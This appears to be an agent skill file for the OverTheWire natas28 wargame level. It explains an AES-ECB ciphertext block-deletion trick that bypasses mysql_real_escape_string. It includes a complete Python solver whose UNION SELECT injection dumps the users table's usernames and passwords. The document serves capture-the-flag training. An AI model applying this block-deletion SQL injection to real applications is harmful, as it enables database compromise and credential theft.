---
name: natas-28
description: Use when solving OverTheWire natas28 — given natas28 credentials, exploit the AES-ECB-encrypted search query with an ECB block-delete to smuggle a raw quote past mysql_real_escape_string and inject a single-column UNION SELECT that dumps the users table, printing the natas29 password.
---

# natas-28

## Weakness
The search form sends `query` to `index.php`, which escapes it with
`mysql_real_escape_string`, encrypts it with **AES-128-ECB** (then base64+urlencode),
and redirects to `search.php/?query=<ciphertext>`. `search.php` decrypts and runs
`SELECT ... WHERE joke LIKE '%<query>%'` (one output column).

Because the cipher is ECB, identical 16-byte plaintext blocks give identical ciphertext
blocks. Probing with growing `A`s shows the plaintext is a **fixed 38-byte prefix**, then
the (escaped) input, then a **29-byte suffix** (PKCS7-padded).

A raw `'` is escaped to `\'`, which breaks naive SQLi. Smuggle a clean quote with an
**ECB block-delete**:

```
input            = 'A'*25 + "'" + <sql>
after escaping   = 'A'*25 + '\' + "'" + <sql>
block3 (48-63)   = 'A'*15 + '\'        <-- delete this ciphertext block
```

Deleting ciphertext block3 (bytes 48-63) removes the padding A's **and** the escaping
backslash, so the decrypted query becomes `...LIKE '%AAAAAAAAAA' <sql>` — the quote now
closes the string literal cleanly and `<sql>` (a 1-column `UNION SELECT`) executes. The DB
has a `users` table with `username`/`password`, so we UNION it to read natas29's password.

## Solve
Run the solver with the natas28 password:

```
python3 solve.py <natas28_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, urllib.parse, base64, urllib.error

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas28_password>")
AUTH = base64.b64encode(f'natas28:{PW}'.encode()).decode()
IDX  = 'http://natas28.natas.labs.overthewire.org/index.php'
SRCH = 'http://natas28.natas.labs.overthewire.org/search.php/'

class NoRedir(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k): return None
OP = urllib.request.build_opener(NoRedir())

def _req(r):
    for _ in range(4):
        try:
            return OP.open(r, timeout=15)
        except urllib.error.HTTPError as e:
            return e
        except Exception:
            pass
    return None

def encrypt(query):
    data = urllib.parse.urlencode({'query': query}).encode()
    r = urllib.request.Request(IDX, data=data); r.add_header('Authorization', 'Basic ' + AUTH)
    loc = _req(r).headers.get('Location', '')
    return base64.b64decode(urllib.parse.unquote(re.search(r'query=([^\s]+)', loc).group(1)))

def submit(ct):
    q = urllib.parse.quote(base64.b64encode(ct).decode())
    r = urllib.request.Request(SRCH + '?query=' + q); r.add_header('Authorization', 'Basic ' + AUTH)
    return _req(r).read().decode(errors='replace')

def inject(sql):
    ct = encrypt('A'*25 + "'" + sql)
    return submit(ct[:48] + ct[64:])          # delete block3 (15 A's + backslash)

body = inject(" UNION SELECT group_concat(username,0x3a,password separator 0x0a) FROM users -- -")
m = re.search(r'natas29:([A-Za-z0-9]+)', body)
print(m.group(1) if m else 'NOT FOUND')
```

## Notes
- Must run from a host that can reach `*.natas.labs.overthewire.org` (the user's desktop x1c, not the box).
- The 38-byte prefix means input starts 6 bytes into block 3; `'A'*25` aligns things so block index 3 (bytes 48-63) holds exactly 15 A's + the escaping backslash, which is the block to delete.
- Derives the password live; nothing is hardcoded.
